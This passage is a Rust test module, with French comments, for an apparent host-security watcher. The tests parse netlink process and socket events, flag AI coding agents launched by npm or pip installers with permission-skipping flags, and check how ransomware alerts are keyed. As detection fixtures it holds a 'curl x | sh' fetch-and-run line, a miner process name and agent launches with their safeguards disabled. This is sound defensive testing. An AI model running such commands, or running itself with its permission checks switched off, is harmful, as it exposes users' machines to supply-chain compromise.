            [EvenementProc::Lancement { pid: 1 }, EvenementProc::Lancement { pid: 2 }]
        );
        let bon = message_proc(1, 0, 0, PROC_EVENT_EXEC, [3, 3, 0, 0, 0, 0]);
        // Tronqué : la longueur annoncée dépasse ce qui est là.
        assert_eq!(lire_evenements_proc(&bon[..60]), []);
        // Un autre connecteur (idx ≠ 1).
        assert_eq!(
            lire_evenements_proc(&message_proc(2, 0, 0, PROC_EVENT_EXEC, [3, 3, 0, 0, 0, 0])),
            []
        );
        // Un autre type de message netlink.
        let mut autre = bon.clone();
        autre[4..6].copy_from_slice(&2u16.to_ne_bytes());
        assert_eq!(lire_evenements_proc(&autre), []);
        // Des données plus longues que le message.
        let mut trop = bon;
        trop[32..34].copy_from_slice(&200u16.to_ne_bytes());
        assert_eq!(lire_evenements_proc(&trop), []);
    }

    #[test]
    fn evenements_sans_interet() {
        for what in [4, 0x40, 0x200, 0x4000_0000] {
            assert_eq!(
                lire_evenements_proc(&message_proc(1, 0, 0, what, [5, 5, 0, 0, 0, 0])),
                [EvenementProc::Autre]
            );
        }
    }

    #[test]
    fn demandes_d_abonnement_exactes() {
        let ecouter = demande_abonnement(PROC_CN_MCAST_LISTEN, 0x0102_0304);
        let mut attendu = 40u32.to_ne_bytes().to_vec();
        attendu.extend_from_slice(&3u16.to_ne_bytes());
        attendu.extend_from_slice(&0u16.to_ne_bytes());
        for v in [0x0102_0304u32, 0, 1, 1, 0x0102_0304, 0x0102_0304] {
            attendu.extend_from_slice(&v.to_ne_bytes());
        }
        attendu.extend_from_slice(&4u16.to_ne_bytes());
        attendu.extend_from_slice(&0u16.to_ne_bytes());
        attendu.extend_from_slice(&1u32.to_ne_bytes());
        assert_eq!(ecouter.to_vec(), attendu);
        let ignorer = demande_abonnement(PROC_CN_MCAST_IGNORE, 0x0102_0304);
        assert_eq!(ignorer[..36], ecouter[..36]);
        assert_eq!(ignorer[36..], 2u32.to_ne_bytes());
    }

    /// Un message de sock_diag : inet_diag_msg (famille, état, ports, adresses…) puis, si `protocole`, l'attribut
    /// INET_DIAG_PROTOCOL.
    fn message_prise(famille: u8, locale: (&[u8], u16), distante: (&[u8], u16), protocole: Option<u8>) -> Vec<u8> {
        let mut corps = vec![0u8; 72];
        corps[0] = famille;
        corps[1] = 7;
        corps[4..6].copy_from_slice(&locale.1.to_be_bytes());
        corps[6..8].copy_from_slice(&distante.1.to_be_bytes());
        corps[8..8 + locale.0.len()].copy_from_slice(locale.0);
        corps[24..24 + distante.0.len()].copy_from_slice(distante.0);
        if let Some(p) = protocole {
            corps.extend_from_slice(&5u16.to_ne_bytes());
            corps.extend_from_slice(&INET_DIAG_PROTOCOL.to_ne_bytes());
            corps.extend_from_slice(&[p, 0, 0, 0]);
        }
        let mut o = entete(16 + corps.len(), SOCK_DIAG_BY_FAMILY);
        o.extend(corps);
        o
    }

    #[test]
    fn fins_de_prises() {
        let v4 = message_prise(AF_INET, (&[192, 168, 1, 10], 51000), (&[203, 0, 113, 7], 443), Some(6));
        assert_eq!(
            lire_fins_de_prises(&v4),
            [FinPrise {
                protocole: Some(6),
                locale: "192.168.1.10:51000".parse().unwrap(),
                distante: "203.0.113.7:443".parse().unwrap(),
                etat: 7,
            }]
        );
        let six: Ipv6Addr = "2001:db8::7".parse().unwrap();
        let v6 = message_prise(AF_INET6, (&[0; 16], 5353), (&six.octets(), 53), Some(17));
        let f = &lire_fins_de_prises(&v6)[0];
        assert_eq!((f.protocole, f.distante), (Some(17), SocketAddr::new(six.into(), 53)));
        let mappee: Ipv6Addr = "::ffff:198.51.100.9".parse().unwrap();
        let m = message_prise(AF_INET6, (&[0; 16], 1), (&mappee.octets(), 80), None);
        let f = &lire_fins_de_prises(&m)[0];
        assert_eq!(f.distante.ip(), IpAddr::V4(Ipv4Addr::new(198, 51, 100, 9)));
        assert_eq!(f.protocole, None);
        // Corps tronqué, famille inconnue : rien.
        assert_eq!(lire_fins_de_prises(&v4[..80]), []);
        assert_eq!(
            lire_fins_de_prises(&message_prise(1, (&[0; 4], 1), (&[0; 4], 1), None)),
            []
        );
    }

    proptest! {
        #[test]
        fn aucun_octet_ne_fait_planter(octets in prop::collection::vec(any::<u8>(), 0..400)) {
            let _ = lire_evenements_proc(&octets);
            let _ = lire_fins_de_prises(&octets);
        }

        #[test]
        fn aucun_corps_ne_fait_planter(corps in prop::collection::vec(any::<u8>(), 0..200), genre in prop_oneof![Just(3u16), Just(20u16)]) {
            let mut o = entete(16 + corps.len(), genre);
            o.extend(corps);
            let _ = lire_evenements_proc(&o);
            let _ = lire_fins_de_prises(&o);
        }
    }

    #[test]
    fn version_du_noyau() {
        assert_eq!(noyau_suffisant("6.5.13"), Some(false));
        assert_eq!(noyau_suffisant("6.6"), Some(true));
        assert_eq!(noyau_suffisant("6.10.2"), Some(true));
        assert_eq!(noyau_suffisant("7.1.3-2-arch1"), Some(true));
        assert_eq!(noyau_suffisant("5.15.0-91-generic"), Some(false));
        assert_eq!(noyau_suffisant("abc"), None);
        assert_eq!(noyau_suffisant("6"), None);
    }

    #[test]
    fn lignes_de_commande() {
        assert_eq!(
            ligne_de_commande(b"sh\0-c\0curl x | sh\0").as_deref(),
            Some("sh -c curl x | sh")
        );
        assert_eq!(ligne_de_commande(b""), None);
        assert_eq!(ligne_de_commande(b"\0\0"), None);
    }

    const STATUS: &str = "Name:\tbash\nUmask:\t0022\nState:\tS (sleeping)\nTgid:\t200\nPid:\t200\nPPid:\t100\n";
    const ZOMBIE: &str = "Name:\txmrig\nState:\tZ (zombie)\nPPid:\t100\n";

    #[test]
    fn trois_lectures() {
        let complet = lecture_de(200, Some("/usr/bin/bash".into()), Some(b"bash\0-l\0"), Some(STATUS));
        let Lecture::Complet(p) = complet else {
            panic!("{complet:?}")
        };
        assert_eq!(
            (p.nom.as_str(), p.parent, p.chemin.as_deref(), p.ligne.as_deref()),
            ("bash", Some(100), Some("/usr/bin/bash"), Some("bash -l"))
        );
        let efface = lecture_de(200, Some("/tmp/x (deleted)".into()), None, Some(STATUS));
        assert!(matches!(efface, Lecture::Complet(ref p) if p.sans_fichier && p.chemin.as_deref() == Some("/tmp/x")));
        // Un zombie ne donne plus que son nom, même si une ligne traînait.
        let zombie = lecture_de(201, None, Some(b""), Some(ZOMBIE));
        assert!(matches!(zombie, Lecture::NomSeul(ref p) if p.nom == "xmrig" && p.parent == Some(100)));
        assert!(matches!(lecture_de(202, None, None, None), Lecture::Parti));
        // Un autre compte : la ligne sans le programme.
        let autre = lecture_de(203, None, Some(b"/usr/bin/sleep\x0030\0"), None);
        assert!(matches!(autre, Lecture::Complet(ref p) if p.nom == "sleep" && p.chemin.is_none()));
    }

    #[test]
    fn status_avec_un_nom_qui_n_est_pas_de_l_utf8() {
        // Le noyau écrit le nom court tel quel : un octet 0xff (prctl, nom de fichier) ne doit pas faire perdre le
        // parent ni l'état zombie, donc le jugement sur le nom.
        let octets = b"Name:\tx\xffmrig\nState:\tZ (zombie)\nPPid:\t100\n";
        let status = status_lisible(octets);
        let lu = lecture_de(204, None, Some(b""), Some(&status));
        assert!(
            matches!(lu, Lecture::NomSeul(ref p) if p.nom == "x\u{fffd}mrig" && p.parent == Some(100)),
            "{lu:?}"
        );
        let vivant = status_lisible(b"Name:\t\xfe\nState:\tS (sleeping)\nPPid:\t7\n");
        let lu = lecture_de(205, None, Some(b"/home/alice/a\0"), Some(&vivant));
        assert!(matches!(lu, Lecture::Complet(ref p) if p.parent == Some(7)), "{lu:?}");
    }

    fn en_marche(pid: u32, nom: &str, ligne: Option<&str>) -> EnMarche {
        EnMarche {
            pid,
            parent: Some(1),
            nom: nom.into(),
            chemin: None,
            ligne: ligne.map(str::to_string),
            ..EnMarche::default()
        }
    }

    /// COM-AGT-007 au lancement, sur des lectures fabriquées : un installeur plus haut fait une alerte notifiée (sa
    /// clé nomme l'agent, l'installeur, son numéro et son départ, jamais la ligne) ; lancé d'un terminal, une
    /// information ; un ancêtre né après l'agent (numéro repris) ne compte que par le nom que la table lui connaît,
    /// mais un ancêtre qui a changé de nom (titre réécrit par npm) reste lui-même ; un agent sans drapeau, un nom seul
    /// ou un lancement de Vanguard : rien ; des arguments coupés : « non vérifié ».
    #[test]
    fn agent_sans_garde_fou_au_lancement() {
        use crate::machine::agents_ia::lancement::{Argv, EtatArgv};
        use std::collections::HashMap;
        let lance = |ligne: &str, ancetres: &[(u32, &str)]| Lance {
            ancetres: ancetres.iter().map(|(p, n)| (*p, (*n).to_string())).collect(),
            ..lance(
                Lecture::Complet(en_marche(300, "claude", Some(ligne))),
                &["npm", "sh", "claude"],
                false,
            )
        };
        let mut npm_reecrit = en_marche(295, "npm install paq", None);
        npm_reecrit.argv = Some(Argv::de(vec![
            "npm install paquet-piege".to_string(),
            String::new(),
            String::new(),
        ]));
        let proc_: HashMap<u32, Relu> = [
            (299, en_marche(299, "sh", Some("sh -c claude")), 50),
            (298, en_marche(298, "node", Some("node /usr/bin/npm install")), 40),
            (297, en_marche(297, "bash", Some("-bash")), 30),
            (296, en_marche(296, "node", Some("node /usr/bin/npm install")), 200),
            (295, npm_reecrit, 45),
        ]
        .into_iter()
        .map(|(pid, p, debut)| (pid, Relu { p, debut }))
        .collect();
        let relire = |pid: u32| proc_.get(&pid).cloned();
        let juge = |l: &Lance| juger_agent(l, Some(100), &relire);
        let drapeau = "claude --dangerously-skip-permissions";
        let a = juge(&lance(drapeau, &[(299, "sh"), (298, "node"), (297, "bash")])).unwrap();
        assert!(a.grave && a.cle == "agent|Claude Code|npm|@298-40", "{a:?}");
        assert_eq!(cle_des_normales(&a.cle), "agent|Claude Code|npm");
        assert!(a.texte.contains("(PID 300)") && a.texte.contains("npm"), "{}", a.texte);
        // Sans installeur : une information, au journal seulement, qui ne dit pas le lancement voulu.
        let a = juge(&lance(drapeau, &[(297, "bash")])).unwrap();
        assert!(!a.grave && a.cle == "agent|Claude Code|-", "{a:?}");
        assert!(a.texte.contains("aucun installeur vu"), "{}", a.texte);
        // Le numéro 296 repris par un programme né après l'agent : ce qui est relu ne compte pas, son nom de la table
        // (« bash ») seul.
        let a = juge(&lance(drapeau, &[(296, "bash")])).unwrap();
        assert!(!a.grave, "{a:?}");
        // npm a réécrit son titre depuis son lancement (la table le connaît « node ») : né avant l'agent, c'est lui.
        let a = juge(&lance(drapeau, &[(299, "sh"), (295, "node")])).unwrap();
        assert!(a.grave && a.cle == "agent|Claude Code|npm|@295-45", "{a:?}");
        // Le départ de l'agent inconnu : seul le nom de la table fait foi.
        let a = juger_agent(&lance(drapeau, &[(295, "node")]), None, &relire).unwrap();
        assert!(!a.grave, "{a:?}");
        // Parti avant d'être relu, l'ancêtre compte par son nom de la table.
        let a = juge(&lance(drapeau, &[(42, "npm")])).unwrap();
        assert!(a.grave && a.cle == "agent|Claude Code|npm|@42--", "{a:?}");
        assert!(juge(&lance("claude -p bonjour", &[(298, "node")])).is_none());
        let mut l = lance(drapeau, &[(298, "node")]);
        l.de_vanguard = true;
        assert!(juge(&l).is_none());
        let nom_seul = Lance {
            ancetres: vec![(298, "node".to_string())],
            ..lance_nom_seul()
        };
        assert!(juge(&nom_seul).is_none());
        // Coupée à la borne, sans drapeau vu : non vérifié, jamais rien ; une information sans installeur.
        let mut coupe = en_marche(300, "claude", Some("claude -p x"));
        coupe.argv = Some(Argv {
            args: vec!["claude".to_string(), "-p".to_string()],
            etat: EtatArgv::Coupe,
        });
        let sous = |ancetres: Vec<(u32, String)>| Lance {
            ancetres,
            ..self::lance(Lecture::Complet(coupe.clone()), &["node", "claude"], false)
        };
        let a = juge(&sous(vec![(297, "bash".to_string())])).unwrap();
        assert!(!a.grave && a.cle == "agent|Claude Code|non-verifie", "{a:?}");
        assert!(a.texte.contains("16 Kio"), "{}", a.texte);
        // Sous npm (« claude -p "<17 Kio>" --dangerously-skip-permissions », le drapeau au-delà de la borne) : une
        // alerte grave, jamais une information muette.
        let a = juge(&sous(vec![(298, "node".to_string())])).unwrap();
        assert!(a.grave && a.cle == "agent|Claude Code|npm|non-verifie|@298-40", "{a:?}");
        assert!(
            a.texte.contains("lancé par npm") && a.texte.contains("16 Kio"),
            "{}",
            a.texte
        );
    }

    fn lance_nom_seul() -> Lance {
        lance(Lecture::NomSeul(en_marche(300, "claude", None)), &["claude"], false)
    }

    /// Le faux agent de la chasse (un script « claude » lancé par un script « npm »), lancé pour de vrai, vu par le
    /// jugement du veilleur sur ce que /proc donne à l'instant.
    #[test]
    fn faux_agent_vu_au_lancement() {
        let Some(faux) = crate::machine::chasse::agents_en_marche::faux_agent_sous_npm("veilleur") else {
            return crate::essais::saute("/bin/sh absent, ou script impossible à lancer dans le dossier des essais");
        };
        let l = Lance {
            pid: faux.agent_pid,
            parent: Some(faux.npm_pid),
            lecture: lire_proc(faux.agent_pid),
            lignee: vec!["npm".to_string(), "claude".to_string()],
            ancetres: vec![(faux.npm_pid, "npm".to_string())],
            relectures: ANCETRES_RELUS_MAX,
            de_vanguard: false,
            tenu: None,
        };
        let a = juger_agent_lu(&l);
        let npm_pid = faux.npm_pid;
        drop(faux);
        let a = a.unwrap();
        assert!(
            a.grave && a.cle.starts_with(&format!("agent|Claude Code|npm|@{npm_pid}-")),
            "{a:?}"
        );
    }

    /// Le vrai chemin d'un lancement : une table remplie par de vrais lancements (le faux « npm », puis le faux agent
    /// qu'il lance), `porter_lancement` puis `traiter` avec un débit neuf : l'alerte grave est notée au tableau de
    /// bord, sous la clé des normales (l'agent et l'installeur, sans son numéro).
    #[test]
    fn agent_vu_par_traiter() {
        let Some(faux) = crate::machine::chasse::agents_en_marche::faux_agent_sous_npm("traiter") else {
            return crate::essais::saute("/bin/sh absent, ou script impossible à lancer dans le dossier des essais");
        };
        let mut t = Table::default();
        let non = |_: u32, _: Option<&str>| false;
        let encore = |_: u32, _: Option<u64>| false;
        let _ = porter_lancement(&mut t, faux.npm_pid, lire_un_lancement(faux.npm_pid), &non, &encore);
        let l = porter_lancement(&mut t, faux.agent_pid, lire_un_lancement(faux.agent_pid), &non, &encore);
        let mut etat = Etat::default();
        let mut debit = Debit::default();
        let serveurs = ServeursDeCommande::pour_essai(&[], &[]);
        let mut fichiers = crate::protection::sources::Fichiers::pour_essai(Vec::new());
        traiter(Vu::Lance(l), &mut etat, &mut debit, &serveurs, &mut fichiers);
        let agent = faux.agent_pid;
        drop(faux);
        let vue = format!("(PID {agent})");
        // Au tableau : la clé des normales, sans le numéro de l'installeur (`cle_des_normales`).
        let cle = "veilleur|agent|Claude Code|npm";
        let alertes = tableau::alertes();
        assert!(
            alertes
                .iter()
                .any(|a| a.texte.contains(&vue) && a.cle.as_deref() == Some(cle)),
            "{:?}",
            alertes.iter().filter(|a| a.texte.contains(&vue)).collect::<Vec<_>>()
        );
    }

    /// Les ancêtres relus le sont jusqu'à `CHAINE_MAX` ; ceux que la rafale ne laisse pas relire comptent par leur nom,
    /// et la lignée est dite non lue en entier : jamais « aucun installeur vu ».
    #[test]
    fn ancetres_relus_bornes() {
        let npm = Relu {
            p: en_marche(500, "node", Some("node /usr/bin/npm install")),
            debut: 10,
        };
        let relire = |pid: u32| (pid == 500).then(|| npm.clone());
        let l = |rang: usize, relectures: usize| {
            let mut ancetres: Vec<(u32, String)> = (0..20u32).map(|k| (400 + k, "bash".to_string())).collect();
            ancetres[rang] = (500, "node".to_string());
            Lance {
                ancetres,
                relectures,
                ..lance(
                    Lecture::Complet(en_marche(300, "claude", Some("claude --dangerously-skip-permissions"))),
                    &["claude"],
                    false,
                )
            }
        };
        let a = juger_agent(&l(16, ANCETRES_RELUS_MAX), Some(100), &relire).unwrap();
        assert!(a.grave && a.cle.starts_with("agent|Claude Code|npm|"), "{a:?}");
        // La rafale n'a laissé relire que 10 ancêtres : npm, au rang 16, n'est pas vu ; la lignée non lue est dite.
        let a = juger_agent(&l(16, 10), Some(100), &relire).unwrap();
        assert!(
            a.grave && a.cle.starts_with("agent|Claude Code|lignee-non-lue"),
            "{a:?}"
        );
        assert!(a.texte.contains("Lignée non lue en entier"), "{}", a.texte);
    }

    /// 70 shells emboîtés entre npm et l'agent : la table n'en remonte que `CHAINE_MAX`, sans arriver à init. Pas
    /// d'information muette « aucun installeur vu » : une alerte grave, lignée non vérifiée.
    #[test]
    fn soixante_dix_shells_emboites() {
        let tous = |_: u32| true;
        let mut t = Table::default();
        let lu = |pid: u32, parent: u32, nom: &str| EnMarche {
            parent: Some(parent),
            ..en_marche(pid, nom, Some(nom))
        };
        t.lancement(10, Some(&lu(10, 1, "npm")), false, false, &tous);
        for pid in 11..=80u32 {
            t.lancement(pid, Some(&lu(pid, pid - 1, "sh")), false, false, &tous);
        }
        let agent = EnMarche {
            parent: Some(80),
            ..en_marche(81, "claude", Some("claude --dangerously-skip-permissions"))
        };
        t.lancement(81, Some(&agent), false, false, &tous);
        let ancetres = t.ancetres(81);
        assert_eq!(ancetres.len(), CHAINE_MAX);
        let relire = |pid: u32| {
            Some(Relu {
                p: en_marche(pid, "sh", Some("sh -c x")),
                debut: u64::from(pid),
            })
        };
        let l = Lance {
            ancetres,
            relectures: ANCETRES_RELUS_MAX,
            ..lance(Lecture::Complet(agent), &["sh", "claude"], false)
        };
        let a = juger_agent(&l, Some(1000), &relire).unwrap();
        assert!(
            a.grave && a.cle.starts_with("agent|Claude Code|lignee-non-lue"),
            "{a:?}"
        );
        assert!(a.texte.contains("Lignée non lue en entier"), "{}", a.texte);
        // La même lignée courte (npm à portée) : l'installeur est vu.
        let courte = Lance {
            ancetres: vec![(80, "sh".to_string()), (10, "npm".to_string())],
            relectures: ANCETRES_RELUS_MAX,
            ..lance(
                Lecture::Complet(en_marche(81, "claude", Some("claude --dangerously-skip-permissions"))),
                &["sh", "claude"],
                false,
            )
        };
        let a = juger_agent(&courte, Some(1000), &|_| None).unwrap();
        assert!(a.grave && a.cle.starts_with("agent|Claude Code|npm|"), "{a:?}");
    }

    /// Deux agents lancés par deux installeurs différents : deux alertes graves, deux notifications ; le même
    /// installeur une seconde fois : répétée. Les deux se déclarent normales sous la même clé, sans l'installeur
    /// lui-même (`cle_des_normales`).
    #[test]
    fn deux_installeurs_deux_notifications() {
        let relire = |_: u32| None;
        let sous = |installeur: u32| Lance {
            ancetres: vec![(installeur, "npm".to_string())],
            ..lance(
                Lecture::Complet(en_marche(300, "claude", Some("claude --dangerously-skip-permissions"))),
                &["npm", "claude"],
                false,
            )
        };
        let mut debit = Debit::default();
        for installeur in [41, 42, 42] {
            let a = juger_agent(&sous(installeur), Some(100), &relire).unwrap();
            assert!(a.grave && cle_des_normales(&a.cle) == "agent|Claude Code|npm", "{a:?}");
            let voulu = if installeur == 42 && debit.deja.keys().any(|c| c.ends_with("|@42--")) {
                Decision::Repete
            } else {
                Decision::Noter { notifier: true }
            };
            assert_eq!(debit.decider(&cle_du_debit(&a.cle, 1000), a.grave, 1000), voulu);
        }
        let info = juger_agent(
            &Lance {
                ancetres: Vec::new(),
                ..sous(0)
            },
            Some(100),
            &relire,
        )
        .unwrap();
        assert!(!info.grave && cle_des_normales(&info.cle) == info.cle, "{info:?}");
    }

    /// Une alerte grave d'agent se déclare normale par la personne (« Ce que Vanguard a appris ») pour cet agent sous
    /// cet installeur : claude sous npx se tait alors à chaque npx ; claude sous pip alerte toujours.
    #[test]
    fn grave_d_agent_declaree_normale_par_installeur() {
        let relire = |_: u32| None;
        let sous = |pid: u32, installeur: &str| Lance {
            pid,
            ancetres: vec![(pid - 1, installeur.to_string())],
            ..lance(
                Lecture::Complet(en_marche(pid, "claude", Some("claude --dangerously-skip-permissions"))),
                &[installeur, "claude"],
                false,
            )
        };
        let npx = juger_agent(&sous(7101, "npx"), Some(100), &relire).unwrap();
        assert!(npx.grave, "{npx:?}");
        crate::protection::normales::declarer(
            &crate::protection::normales::cle_veilleur(cle_des_normales(&npx.cle)),
            "veilleur",
            &npx.titre,
            &npx.texte,
        )
        .unwrap();
        let mut etat = Etat::default();
        let mut debit = Debit::default();
        // Un autre npx (autre numéro) : une autre clé du débit, mais la même clé des normales.
        let npx = juger_agent(&sous(7201, "npx"), Some(100), &relire).unwrap();
        let pip = juger_agent(&sous(7301, "pip"), Some(100), &relire).unwrap();
        assert!(pip.grave, "{pip:?}");
        noter(&npx, &mut etat, &mut debit);
        noter(&pip, &mut etat, &mut debit);
        let alertes = tableau::alertes();
        let vue = |pid: u32| alertes.iter().any(|a| a.texte.contains(&format!("(PID {pid})")));
        assert!(!vue(7201), "claude sous npx, déclaré normal, se tait");
        assert!(vue(7301), "claude sous pip alerte toujours");
    }

    /// 25 lancements d'un agent déclaré normal (chacun sous un autre npx : une autre clé du débit) ne prennent aucune
    /// place du débit : une alerte grave d'une autre clé, ensuite, est encore notée et notifiée.
    #[test]
    fn normales_hors_debit() {
        let relire = |_: u32| None;
        let sous = |pid: u32| Lance {
            pid,
            ancetres: vec![(pid - 1, "pnpm".to_string())],
            ..lance(
                Lecture::Complet(en_marche(pid, "codex", Some("codex --yolo"))),
                &["pnpm", "codex"],
                false,
            )
        };
        let premiere = juger_agent(&sous(8101), Some(100), &relire).unwrap();
        assert!(
            premiere.grave && premiere.cle.starts_with("agent|Codex CLI|pnpm|@8100-"),
            "{premiere:?}"
        );
        crate::protection::normales::declarer(
            &crate::protection::normales::cle_veilleur(cle_des_normales(&premiere.cle)),
            "veilleur",
            &premiere.titre,
            &premiere.texte,
        )
        .unwrap();
        let mut etat = Etat::default();
        let mut debit = Debit::default();
        for k in 0..25u32 {
            let a = juger_agent(&sous(8201 + 2 * k), Some(100), &relire).unwrap();
            noter(&a, &mut etat, &mut debit);
        }
        assert_eq!(
            debit.decider("programme suspect|/tmp/inventee", true, maintenant()),
            Decision::Noter { notifier: true },
            "le débit a été pris par des alertes déclarées normales : {debit:?}"
        );
    }

    /// La clé des normales nomme tous les installeurs de la lignée : « Gemini CLI sous npx » déclaré normal tait
    /// npx → gemini, jamais pip → npx → gemini (un maillon « npx » glissé sous pip).
    #[test]
    fn normale_par_tous_les_installeurs() {
        let relire = |_: u32| None;
        let sous = |pid: u32, installeurs: &[&str]| Lance {
            pid,
            ancetres: installeurs
                .iter()
                .zip(1u32..)
                .map(|(n, k)| (pid - k, (*n).to_string()))
                .collect(),
            ..lance(
                Lecture::Complet(en_marche(pid, "gemini", Some("gemini --yolo"))),
                &["gemini"],
                false,
            )
        };
        let npx = juger_agent(&sous(9101, &["npx"]), Some(100), &relire).unwrap();
        assert_eq!(cle_des_normales(&npx.cle), "agent|Gemini CLI|npx");
        crate::protection::normales::declarer(
            &crate::protection::normales::cle_veilleur(cle_des_normales(&npx.cle)),
            "veilleur",
            &npx.titre,
            &npx.texte,
        )
        .unwrap();
        let deux = juger_agent(&sous(9301, &["npx", "pip"]), Some(100), &relire).unwrap();
        assert!(
            deux.grave && cle_des_normales(&deux.cle) == "agent|Gemini CLI|npx+pip",
            "{deux:?}"
        );
        let mut etat = Etat::default();
        let mut debit = Debit::default();
        noter(
            &juger_agent(&sous(9201, &["npx"]), Some(100), &relire).unwrap(),
            &mut etat,
            &mut debit,
        );
        noter(&deux, &mut etat, &mut debit);
        let alertes = tableau::alertes();
        let vue = |pid: u32| alertes.iter().any(|a| a.texte.contains(&format!("(PID {pid})")));
        assert!(!vue(9201), "npx → gemini, déclaré normal, se tait");
        assert!(vue(9301), "pip → npx → gemini alerte");
    }

    /// Un processus lancé par l'essai, tué et attendu quoi qu'il arrive.
    struct Tourne(std::process::Child);

    /// La commande sans variable de chargement (cargo pose LD_LIBRARY_PATH aux essais) : sinon chaque clé serait
    /// `non-lie|chargement`, et l'essai ne verrait plus rien d'autre.
    fn propre(c: &mut std::process::Command) -> &mut std::process::Command {
        for v in VARIABLES_DE_CHARGEMENT {
            c.env_remove(v);
        }
        c
    }

    impl Drop for Tourne {
        fn drop(&mut self) {
            let _ = self.0.kill();
            let _ = self.0.wait();
        }
    }

    /// Lance `programme args…` et attend que son exec soit fini (`/proc/<pid>/exe` ne désigne plus Vanguard).
    fn tourne(programme: &std::path::Path, args: &[&std::path::Path]) -> Tourne {
        let mut enfant = None;
        for _ in 0..50 {
            match propre(std::process::Command::new(programme).args(args)).spawn() {
                Err(e) if e.raw_os_error() == Some(libc::ETXTBSY) => {
                    std::thread::sleep(std::time::Duration::from_millis(20));
                }
                r => {
                    enfant = Some(r.unwrap());
                    break;
                }
            }
        }
        let t = Tourne(enfant.expect("ne se lance pas (ETXTBSY)"));
        let moi = std::fs::read_link("/proc/self/exe").unwrap();
        for _ in 0..200 {
            if crate::socle::processus::programme(t.0.id()).is_some_and(|p| p != moi) {
                break;
            }
            std::thread::sleep(std::time::Duration::from_millis(10));
        }
        t
    }

    /// La clé des normales d'un rançongiciel pris sur le processus `pid`, telle que `repondre_quasi_certain` la lit.
    fn cle_rancon(pid: u32) -> String {
        format!("veilleur|rancongiciel|{}", objet_rancon(pid))
    }

    fn declarer_rancon(cle: &str) {
        crate::protection::normales::declarer(cle, "rancongiciel", "Vanguard : rançongiciel possible", "inventé")
            .unwrap();
    }

    /// ES-1 A : deux scripts du même interpréteur. Déclarer normal le rançongiciel de l'un (un outil de chiffrement
    /// voulu) ne doit pas taire l'autre : la clé visait le chemin de l'interpréteur (`/proc/<pid>/exe`), et un « normal »
    /// taisait tout rançongiciel du même interpréteur 90 jours. Le même script réécrit (autre empreinte) non plus.
    #[test]
    fn rancongiciel_normal_ne_tait_pas_un_autre_script() {
        let Some(sh) = ["/usr/bin/sh", "/bin/sh"]
            .into_iter()
            .map(std::path::Path::new)
            .find(|c| c.is_file())
        else {
            return crate::essais::saute("sh absent");
        };
        let d = crate::essais::Jetable::nouveau("rancon-scripts");
        let (voulu, autre) = (d.join("chiffrer-voulu.sh"), d.join("chiffrer-autre.sh"));
        std::fs::write(&voulu, "sleep 30\n# outil voulu\n").unwrap();
        std::fs::write(&autre, "sleep 30\n# autre\n").unwrap();
        let a = tourne(sh, &[&voulu]);
        let b = tourne(sh, &[&autre]);
        let cle_voulu = cle_rancon(a.0.id());
        declarer_rancon(&cle_voulu);
        assert!(
            crate::protection::normales::est_normale(&cle_voulu),
            "le script voulu, déclaré normal, se tait : {cle_voulu}"
        );
        let cle_autre = cle_rancon(b.0.id());
        assert!(
            !crate::protection::normales::est_normale(&cle_autre),
            "un autre script du même interpréteur se tait : {cle_autre}"
        );
        drop(a);
        std::fs::write(&voulu, "sleep 30\n# outil voulu, réécrit\n").unwrap();
        let a2 = tourne(sh, &[&voulu]);
        let cle_reecrit = cle_rancon(a2.0.id());
        assert!(
            !crate::protection::normales::est_normale(&cle_reecrit),
            "le script réécrit garde le choix : {cle_reecrit}"
        );
    }

    /// ES-1 A : un programme effacé puis remplacé au même chemin n'hérite pas du choix « normal » de l'ancien (la clé
    /// retirait « (deleted) ») ; l'ancien, effacé, ne se déclare pas normal non plus.
    #[test]
    fn rancongiciel_normal_pas_herite_au_meme_chemin() {
        use crate::protection::sources::tests as s;
        let d = crate::essais::Jetable::nouveau("rancon-remplace");
        let Some(f) = s::programme_jetable(&d, "outil", b"version voulue") else {
            return crate::essais::saute("sleep absent");
        };
        let a = tourne(&f, &[std::path::Path::new("30")]);
        let cle_voulu = cle_rancon(a.0.id());
        declarer_rancon(&cle_voulu);
        assert!(crate::protection::normales::est_normale(&cle_voulu), "{cle_voulu}");
        std::fs::remove_file(&f).unwrap();
        assert!(s::programme_jetable(&d, "outil", b"version piegee").is_some());
        let b = tourne(&f, &[std::path::Path::new("30")]);
        for (quoi, pid) in [("remplaçant", b.0.id()), ("effacé", a.0.id())] {
            let cle = cle_rancon(pid);
            assert!(
                !crate::protection::normales::est_normale(&cle),
                "{quoi} : hérite du choix : {cle}"
            );
            declarer_rancon(&cle);
            if quoi == "effacé" {
                assert!(
                    !crate::protection::normales::est_normale(&cle),
                    "un programme effacé se déclare normal : {cle}"
                );
            }
        }
    }

    /// ES-1 A : le script d'un interpréteur nommé relatif se lit depuis le dossier courant du processus (ses liens
    /// suivis) ; du code dans la ligne (« sh -c ») ne lie rien : l'alerte ne se déclare pas normale, et le dit.
    #[test]
    fn rancongiciel_script_relatif_et_code_dans_la_ligne() {
        let Some(sh) = ["/usr/bin/sh", "/bin/sh"]
            .into_iter()
            .map(std::path::Path::new)
            .find(|c| c.is_file())
        else {
            return crate::essais::saute("sh absent");
        };
        let d = crate::essais::Jetable::nouveau("rancon-relatif");
        std::fs::write(d.join("chiffrer.sh"), "sleep 30\n").unwrap();
        let relatif = {
            let mut c = std::process::Command::new(sh);
            propre(&mut c).arg("chiffrer.sh").current_dir(&d);
            Tourne(c.spawn().unwrap())
        };
        let ligne = tourne(
            sh,
            &[std::path::Path::new("-c"), std::path::Path::new("sleep 30; true")],
        );
        // L'exec fini (/proc/<pid>/exe n'est plus Vanguard) avant de lire.
        let moi = std::fs::read_link("/proc/self/exe").unwrap();
        for _ in 0..200 {
            if crate::socle::processus::programme(relatif.0.id()).is_some_and(|p| p != moi) {
                break;
            }
            std::thread::sleep(std::time::Duration::from_millis(10));
        }
        let reel = d.join("chiffrer.sh").canonicalize().unwrap();
        let cle = cle_rancon(relatif.0.id());
        assert!(
            cle.contains(&format!("|script:{}|sha256:", reel.display())),
            "script relatif pas résolu : {cle}"
        );
        declarer_rancon(&cle);
        assert!(crate::protection::normales::est_normale(&cle), "{cle}");
        let cle = cle_rancon(ligne.0.id());
        assert!(cle.starts_with("veilleur|rancongiciel|non-lie|script|"), "{cle}");
        declarer_rancon(&cle);
        assert!(!crate::protection::normales::est_normale(&cle), "{cle}");
    }

    /// ES-1, même défaut ailleurs : l'alerte d'un programme certain non arrêté (pas d'accord, protection active
    /// coupée), déclarée normale, ne tait pas un autre programme certain posé au même chemin : la clé lie l'empreinte de
